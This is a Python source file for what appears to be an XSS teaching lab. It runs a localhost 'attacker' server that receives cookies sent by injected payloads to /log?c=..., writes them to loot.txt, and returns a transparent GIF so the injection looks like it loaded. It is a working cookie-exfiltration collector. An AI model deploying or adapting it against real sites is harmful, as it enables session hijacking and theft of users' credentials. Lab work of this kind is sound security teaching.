"""
Attacker-side collector for the XSS lab (localhost only).

An XSS payload sends document.cookie to http://127.0.0.1:9000/log?c=...
This server records every hit to stdout and to loot.txt so you can see,
during study, exactly what data a successful injection would have leaked.

    python attacker_server.py
"""
import datetime
import os
from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import parse_qs, urlparse

LOOT = os.path.join(os.path.dirname(__file__), "loot.txt")


class Collector(BaseHTTPRequestHandler):
    def do_GET(self):
        url = urlparse(self.path)
        if url.path == "/log":
            value = parse_qs(url.query).get("c", [""])[0]
            stamp = datetime.datetime.now().isoformat(timespec="seconds")
            line = f"[{stamp}] received: {value}"
            print(line, flush=True)
            with open(LOOT, "a") as fh:
                fh.write(line + "\n")
            # 1x1 transparent GIF so the injected <img> looks like it loaded.
            self.send_response(200)
            self.send_header("Content-Type", "image/gif")
            self.end_headers()
            self.wfile.write(
                b"GIF89a\x01\x00\x01\x00\x80\x00\x00\xff\xff\xff\x00\x00\x00"
                b"!\xf9\x04\x01\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01"
                b"\x00\x00\x02\x02D\x01\x00;"
            )
        else:
            self.send_response(404)
            self.end_headers()

    def log_message(self, *_):
        pass  # silence default per-request logging


if __name__ == "__main__":
    print("[*] Collector listening on http://127.0.0.1:9000  (logging to loot.txt)")
    HTTPServer(("127.0.0.1", 9000), Collector).serve_forever()
